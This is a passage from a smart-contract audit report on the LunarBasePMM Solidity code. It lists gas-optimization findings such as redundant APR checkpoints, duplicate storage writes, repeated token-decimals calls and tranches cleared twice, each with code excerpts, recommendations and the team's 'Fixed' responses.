`_checkpointApr()` recomputes and rewrites the aggregate every time, with no early return when it has already run in the current second:

```solidity
// src/libraries/YieldLib.sol:105-113
function _checkpointApr(PositionManagerStorage.Layout storage self) private {
    self.aprNumerator = _previewAprNumerator(self);
    self.aprLastUpdate = block.timestamp.toUint40();
}

function _previewAprNumerator(PositionManagerStorage.Layout storage self) private view returns (uint256) {
    if (!self.aprAccountingInitialized) revert IPositionManagerErrors.PM__AprAccountingNotInitialized();
    return self.aprNumerator + self.annualAprWeight * (block.timestamp - self.aprLastUpdate);
}
```

Two entry points reach it twice in one call:

- `claimFees()`: `settleYield()` (line 31), then `consumeYield()` (line 82) (`src/libraries/PositionManagerLib.sol:196-200`);
- a deposit into an existing position: `settleYield()`, then `increaseAprWeight()` (line 53) (`src/libraries/PositionManagerLib.sol:341-345`).

The second pass adds zero (elapsed time is zero) and stores the same two values again.

## Location of Affected Code

File: [src/libraries/YieldLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/YieldLib.sol)

- `settleYield()` (L29-L50): `_checkpointApr(self);` (L31)
- `increaseAprWeight()` (L52-L58): `_checkpointApr(self);` (L53)
- `consumeYield()` (L81-L85): `_checkpointApr(self);` (L82)
- `_checkpointApr()` (L105-L108)
- `_previewAprNumerator()` (L110-L113)

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `claimFees()` (L176-L207): `settleYield()` followed by `consumeYield()` (L196-L200)
- `_applyDepositToPosition()` (L331-L349): `settleYield()` followed by `increaseAprWeight()` (L341-L345)

## Impact

Each affected call repeats three storage reads and two same-value writes. No behaviour changes.

## Recommendation

Return early from `_checkpointApr()` when `aprLastUpdate == block.timestamp`.

## Team Response

Fixed.

# [G-04] `settleYield` Writes `aprNumerator` Twice and Computes the Same Product Twice

## Severity

Gas Optimization

## Description

For an accruing position, `settleYield()` checkpoints the aggregate, which stores `aprNumerator`, and a few lines later stores it again to remove the rounding remainder:

```solidity
// src/libraries/YieldLib.sol:31, :37-40
_checkpointApr(self);
...
uint256 earnedWealth = previewYieldWealth(self, positionId, uint256(lastAccrual), pos.fee.yieldRate);
// The existing individual settlement discards this fraction when its timestamp advances.
// Remove it from the aggregate too, so discarded dust cannot become permanent treasury debt.
self.aprNumerator -= mulmod(uint256(pos.core.principalWealth) * pos.fee.yieldRate, block.timestamp - lastAccrual, BPS * YEAR);
```

`previewYieldWealth()` computes the quotient of the same product with a 512-bit `mulDiv()`:

```solidity
// src/libraries/YieldLib.sol:130-131
uint256 elapsed = block.timestamp - lastAccrual;
return Math.mulDiv(principalWealth, uint256(aprBps) * elapsed, BPS * YEAR);
```

So the product `principalWealth * yieldRate * elapsed` is formed twice, once for the quotient and once for the remainder, and the aggregate slot is written twice.

## Location of Affected Code

File: [src/libraries/YieldLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/YieldLib.sol)

- `settleYield()` (L29-L50)
- `previewYieldWealth()` (L115-L132)

## Impact

One extra storage write and one extra wide multiplication on every settlement of an accruing position, which is every claim, top-up and withdrawal request. No behaviour changes.

## Recommendation

Compute the product once, take the quotient and the remainder from it, and fold the remainder into the single `aprNumerator` write.

## Team Response

Fixed.

# [G-05] Token Decimals Are Fetched Twice per Claim and per Withdrawal

## Severity

Gas Optimization

## Description

A claim reads both tokens' decimals and then asks for the price:

```solidity
// src/libraries/PositionManagerLib.sol:479-483
uint8 xDecimals = ValuationLib.tokenDecimals(tokenX);
uint8 yDecimals = ValuationLib.tokenDecimals(tokenY);

claimState.feeRecipient = pos.fee.feeRecipient;
claimState.settlePriceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
```

`currentPriceWad()` reads the same two values again:

```solidity
// src/libraries/ValuationLib.sol:24
priceWad = priceXInYWad(core.state.anchorPrice, tokenDecimals(tokenX), tokenDecimals(tokenY));
```

A withdrawal does the same in the other order:

```solidity
// src/libraries/PositionManagerLib.sol:436-438
state.settlePriceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
state.xDecimals = ValuationLib.tokenDecimals(tokenX);
state.yDecimals = ValuationLib.tokenDecimals(tokenY);
```

For an ERC-20 leg, `tokenDecimals()` is an external `decimals()` call (`src/libraries/ValuationLib.sol:92-95`); only the native asset returns a constant.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `_prepareWithdrawalPayouts()` (L425-L444): price read followed by decimals reads (L436-L438)
- `_prepareClaimExecution()` (L465-L494): decimals reads followed by price read (L479-L483)

File: [src/libraries/ValuationLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/ValuationLib.sol)

- `currentPriceWad()` (L20-L25)
- `tokenDecimals()` (L92-L95)

## Impact

One redundant external call per ERC-20 leg on every claim and every withdrawal: one on a native pool, two on an ERC-20 pair. No behaviour changes.

## Recommendation

Read the decimals once and pass them to a price helper that takes them as arguments. `priceXInYWad()` already has that shape.

## Team Response

Fixed.

# [G-06] Deposit Execution Reads the Request Three Times and Discards a Return Value

## Severity

Gas Optimization

## Description

`executeDeposit()` loads the request to check and set its status:

```solidity
// src/libraries/PositionManagerLib.sol:125-129
IPositionManager.DepositRequest storage req = positions.lpStates[lp].depositRequest;
if (req.status != REQUEST_PENDING) revert IPositionManagerErrors.PM__InvalidRequestStatus();

req.status = REQUEST_EXECUTED;
return _executeDepositCore(core, positions, tokenX, tokenY, lp);
```

`_executeDepositCore()` derives the same storage pointer again and copies the fields to memory (lines 296-301). It then calls `consumeDepositRequest()`, which derives the pointer a third time, reads the two amounts again and returns them:

```solidity
// src/libraries/PoolLib.sol:56-60
function consumeDepositRequest(PositionManagerStorage.Layout storage positions, address lp) public returns (uint112 amountX, uint112 amountY) {
    IPositionManager.DepositRequest storage req = positions.lpStates[lp].depositRequest;

    amountX = req.amountX;
    amountY = req.amountY;
```

The caller ignores the returned amounts:

```solidity
// src/libraries/PositionManagerLib.sol:322
PoolLib.consumeDepositRequest(positions, lp);
```

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `executeDeposit()` (L115-L130): status check and `REQUEST_EXECUTED` write (L125-L129)
- `_executeDepositCore()` (L285-L329)
  - second load of the request (L296-L301)
  - `PoolLib.consumeDepositRequest(positions, lp);` (L322)

File: [src/libraries/PoolLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PoolLib.sol)

- `consumeDepositRequest()` (L56-L69)

## Impact

Repeated mapping-slot derivations and storage reads, and an unused return value, on every executed deposit. No behaviour changes.

## Recommendation

Load the request once and pass the storage pointer and the amounts down. Remove the return values of `consumeDepositRequest()`.

## Team Response

Fixed.

# [G-07] A Withdrawal Clears Each Lock Tranche Twice

## Severity

Gas Optimization

## Description

`settleWithdrawalWealth()` first walks the tranches to total the still-locked wealth, zeroing each one as it goes:

```solidity
// src/libraries/PositionLib.sol:151-158
for (uint16 i = 0; i < trancheCount;) {
    IPositionManager.LockTranche storage tranche = self.positionStates[positionId].lockTranches[i];
    if (tranche.lockedWealth > 0) {
        if (block.timestamp < tranche.expiry) {
            earlyLockedWealth += tranche.lockedWealth;
        }
        tranche.lockedWealth = 0;
    }
```

It then cleans the position up, which walks the same tranches again and deletes the same slots:

```solidity
// src/libraries/PositionLib.sol:170-171
for (uint16 i = 0; i < trancheCount;) {
    delete pState.lockTranches[i];
```

Every withdrawal is a full exit, so both loops always run over every tranche. The pending yield gets the same treatment: `consumeYield()` writes it down to zero (line 62) and the cleanup deletes the position that holds it (line 184).

## Location of Affected Code

File: [src/libraries/PositionLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionLib.sol)

- `settleWithdrawalWealth()` (L43-L65)
- `_consumeEarlyLockedWealth()` (L147-L163)
- `_cleanupPosition()` (L165-L185)

## Impact

Two loops and two writes per tranche where one of each would do, on every withdrawal. The cost grows with the number of deposits the position received.

## Recommendation

Use one loop that reads `lockedWealth` and `expiry` and deletes the tranche. Skip the intermediate zero writes for fields the cleanup deletes.

## Team Response

Fixed.
